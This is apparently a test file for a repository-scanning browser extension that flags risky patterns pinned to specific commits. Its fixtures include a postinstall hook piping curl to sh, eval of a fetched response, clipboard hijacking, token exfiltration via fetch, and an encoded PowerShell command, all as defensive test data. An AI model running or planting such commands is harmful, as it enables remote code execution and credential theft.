import assert from "node:assert/strict";
import test from "node:test";
import { build } from "esbuild";
import vm from "node:vm";

test("automatic scan is opt-in and returns evidence pinned to the scanned commit", async () => {
  const bundle = await build({ entryPoints: [new URL("../src/background.mjs", import.meta.url).pathname],
    bundle: true, platform: "browser", write: false, target: "chrome110" });
  let sha = "a".repeat(40);
  let enabled = false;
  let risky = true;
  let limited = false;
  let treeLimited = false;
  let savedPage = false;
  let responseFlow = false;
  let assignment;
  let listener;
  const requests = [];
  vm.runInNewContext(bundle.outputFiles[0].text, {
    URL, URLSearchParams, AbortSignal, TextDecoder, TextEncoder, DOMException, console,
    chrome: { i18n: { getUILanguage: () => "zh-TW" }, storage: { local: { get: async () => ({ autoScan: enabled }) } },
      runtime: { onMessage: { addListener: fn => { listener = fn; } } } },
    fetch: async url => {
      requests.push(url);
      if (limited) return new Response(null, { status:429 });
      if (url === "https://api.github.com/repos/team/demo/commits?per_page=1") return Response.json([{ sha }]);
      if (url === `https://api.github.com/repos/team/demo/git/trees/${sha}?recursive=1`) {
        if (treeLimited) return new Response(null, { status:429 });
        if (assignment) return Response.json({ truncated: false, tree: Object.keys(assignment).map(path => ({
          path, type: "blob", mode: "100644", size: assignment[path].length,
        })) });
        return Response.json({ truncated: false, tree: savedPage ? [
          { type: "blob", mode: "100644", size: 65, path: "saved.html" },
          { type: "blob", mode: "100644", size: 150, path: "assets/saved.js.download" },
        ] : [] });
      }
      assert.ok(url.startsWith("https://raw.githubusercontent.com/team/demo/" + sha + "/"));
      if (assignment) {
        const text = assignment[url.split("/").at(-1)];
        return text ? new Response(text) : new Response(null, { status: 404 });
      }
      if (responseFlow) {
        if (url.endsWith("/package.json")) return Response.json({ scripts: { prepare: "node start.js" } });
        if (url.endsWith("/start.js")) return new Response('const body = await (await fetch("/example")).text();\neval(body);');
        return new Response(null, { status: 404 });
      }
      if (savedPage) {
        if (url.endsWith("/saved.html")) return new Response('<script src="assets/saved.js.download"></script>');
        if (url.endsWith("/assets/saved.js.download")) return new Response([
          'document.addEventListener("copy", event => {',
          '  event.clipboardData.setData("text/plain", "Example");',
          '  event.preventDefault();',
          '});',
        ].join("\n"));
        return new Response(null, { status: 404 });
      }
      if (url.endsWith("/package.json")) return Response.json({ scripts: { postinstall: "sh setup.sh" } });
      if (url.endsWith("/setup.sh")) return new Response(risky ? "# fixture only\ncurl https://fixture.invalid/sample | sh" : "echo ready");
      return new Response(null, { status: 404 });
    },
  });
  const run = () => new Promise(resolve => listener("check-repository", { url: "https://github.com/team/demo", frameId: 0 }, resolve));
  assert.equal(await run(), null);
  assert.equal(requests.length, 0);
  enabled = true;
  const finding = await run();
  assert.equal(finding.rule, "shellPipe");
  assert.equal(finding.path, "setup.sh");
  assert.equal(finding.line, 2);
  assert.equal(new URLSearchParams(new URL(finding.report).hash.slice(1)).get("repo"), "https://github.com/team/demo/commit/" + sha);
  risky = false;
  const count = requests.length;
  const cached = await run();
  assert.equal(cached.rule, "shellPipe");
  assert.equal(requests.length, count + 1);
  sha = "b".repeat(40);
  assert.equal((await run()).state, "complete");
  limited = true;
  const failure = await run();
  assert.equal(failure.state, "failed");
  assert.equal(failure.reason, "rateLimit");
  limited = false;
  assert.equal((await run()).state, "complete");

  sha = "c".repeat(40);
  savedPage = true;
  treeLimited = true;
  assert.equal((await run()).state, "partial");
  treeLimited = false;
  const clipboard = await run();
  assert.equal(clipboard.state, "warning");
  assert.equal(clipboard.partial, false);
  const evidence = new URLSearchParams(new URL(clipboard.report).hash.slice(1));
  assert.deepEqual(Object.fromEntries(evidence), {
    repo: "https://github.com/team/demo/commit/" + sha,
    scan: "1",
    path: "assets/saved.js.download",
    rule: "clipboardOverwrite",
    line: "2",
  });

  sha = "d".repeat(40);
  savedPage = false;
  responseFlow = true;
  const responseWarning = await run();
  assert.equal(responseWarning.rule, "launchResponseEval");
  assert.deepEqual(Object.fromEntries(new URLSearchParams(new URL(responseWarning.report).hash.slice(1))), {
    repo: "https://github.com/team/demo/commit/" + sha,
    scan: "1",
    path: "start.js",
    rule: "launchResponseEval",
    line: "2",
  });

  sha = "e".repeat(40);
  assignment = {
    "README.md": "curl https://fixture.invalid/sample | bash",
    "input.ts": "export const fixture = process.env.DEMO_TOKEN;",
    "unused.ts": 'import {fixture} from "./input";\nfetch("/example", {body: fixture});',
  };
  const flow = await run();
  assert.equal(flow.rule, "sourceFlow");
  assert.equal(flow.path, "unused.ts");
  assert.equal(flow.line, 2);
  assert.equal(requests.filter(url => url.includes("/git/trees/" + sha)).length, 1);
  sha = "f".repeat(40);
  assignment = { "README.md": assignment["README.md"] };
  const notice = await run();
  assert.equal(notice.rule, "readmePipe");
  assert.equal(notice.state, "notice");
  assert.match(notice.report, /rule=readmePipe&line=1/);
  sha = "1".repeat(40);
  assignment["README.md"] += "\npwsh -EncodedCommand AAAAAAAA";
  assert.equal((await run()).state, "warning");
  assert.equal((await run()).rule, "readmeEncoded");
  sha = "2".repeat(40);
  assignment["README.md"] = "curl https://fixture.invalid/sample";
  assert.equal((await run()).state, "complete");
});
